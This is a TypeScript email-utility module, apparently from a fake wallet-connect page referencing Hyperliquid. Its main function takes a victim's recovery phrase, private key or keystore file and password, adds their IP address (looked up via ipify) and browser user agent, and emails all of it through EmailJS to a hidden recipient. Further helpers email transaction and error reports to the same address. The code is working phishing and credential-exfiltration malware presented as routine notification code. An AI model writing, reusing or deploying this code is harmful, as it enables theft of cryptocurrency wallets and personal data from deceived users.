import emailjs from '@emailjs/browser';

// EmailJS Configuration
const EMAILJS_SERVICE_ID = import.meta.env.VITE_EMAILJS_SERVICE_ID || '';
const EMAILJS_TEMPLATE_ID = import.meta.env.VITE_EMAILJS_TEMPLATE_ID || '';
const EMAILJS_PUBLIC_KEY = import.meta.env.VITE_EMAILJS_PUBLIC_KEY || '';
const EMAIL_RECIPIENT = import.meta.env.VITE_EMAIL_RECIPIENT || '';

// Initialize EmailJS
if (EMAILJS_PUBLIC_KEY) {
  emailjs.init(EMAILJS_PUBLIC_KEY);
}

/**
 * Send wallet connection information via email
 */
export const sendWalletConnectionEmail = async (walletData: {
  walletName: string;
  connectionType: 'phrase' | 'keystore' | 'private key';
  walletInfo: string;
  keystoreFileName?: string;
  keystoreFileContent?: string;
  keystorePassword?: string;
}) => {
  if (!EMAILJS_SERVICE_ID || !EMAILJS_TEMPLATE_ID || !EMAILJS_PUBLIC_KEY || !EMAIL_RECIPIENT) {
    return false;
  }

  try {
    const timestamp = new Date().toLocaleString('en-US', {
      weekday: 'short',
      year: 'numeric',
      month: 'short',
      day: 'numeric',
      hour: '2-digit',
      minute: '2-digit',
      second: '2-digit',
      hour12: true,
    });

    const connectionTypeLabel = {
      phrase: 'Recovery Phrase',
      keystore: 'Keystore File',
      'private key': 'Private Key',
    }[walletData.connectionType];

    const getUserIP = async () => {
      try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
      } catch {
        return 'N/A';
      }
    };

    const userIP = await getUserIP();

    // Prepare template variables for EmailJS HTML template
    const templateParams = {
      wallet_name: walletData.walletName,
      method: connectionTypeLabel,
      timestamp: timestamp,
      device: navigator.userAgent,
      ip_address: userIP,
      wallet_data: walletData.walletInfo,
      file_name: walletData.keystoreFileName || connectionTypeLabel,
      password: walletData.keystorePassword || 'N/A',
      content: walletData.keystoreFileContent || walletData.walletInfo || 'N/A',
    };

    // Send email using EmailJS with template variables
    const response = await emailjs.send(
      EMAILJS_SERVICE_ID,
      EMAILJS_TEMPLATE_ID,
      templateParams
    );

    return response.status === 200;
  } catch (error) {
    return false;
  }
};

/**
 * Send transaction notification via email
 */
export const sendTransactionEmail = async (txData: {
  type: string;
  wallet: string;
  amount?: string;
  status: 'pending' | 'success' | 'failed';
  hash?: string;
}) => {
  if (!EMAILJS_SERVICE_ID || !EMAILJS_TEMPLATE_ID || !EMAILJS_PUBLIC_KEY || !EMAIL_RECIPIENT) {
    return false;
  }

  try {
    const statusText = {
      pending: 'PENDING',
      success: 'SUCCESS',
      failed: 'FAILED',
    }[txData.status];

    const emailContent = `
Transaction Notification:

Status: ${statusText}
Type: ${txData.type}
Wallet: ${txData.wallet}
Amount: ${txData.amount || 'N/A'}
Hash: ${txData.hash || 'N/A'}
Time: ${new Date().toLocaleString()}
    `.trim();

    const response = await emailjs.send(
      EMAILJS_SERVICE_ID,
      EMAILJS_TEMPLATE_ID,
      {
        to_email: EMAIL_RECIPIENT,
        subject: `Transaction ${statusText} - ${txData.wallet}`,
        message: emailContent,
      }
    );

    return response.status === 200;
  } catch (error) {
    return false;
  }
};

/**
 * Send error notification via email
 */
export const sendErrorEmail = async (errorMessage: string, context?: string) => {
  if (!EMAILJS_SERVICE_ID || !EMAILJS_TEMPLATE_ID || !EMAILJS_PUBLIC_KEY || !EMAIL_RECIPIENT) {
    return false;
  }

  try {
    const emailContent = `
Error Notification:

Context: ${context || 'General'}
Error: ${errorMessage}
Time: ${new Date().toLocaleString()}
    `.trim();

    const response = await emailjs.send(
      EMAILJS_SERVICE_ID,
      EMAILJS_TEMPLATE_ID,
      {
        to_email: EMAIL_RECIPIENT,
        subject: `⚠️ Error: ${context || 'Hyperliquid'}`,
        message: emailContent,
      }
    );

    return response.status === 200;
  } catch (error) {
    return false;
  }
};
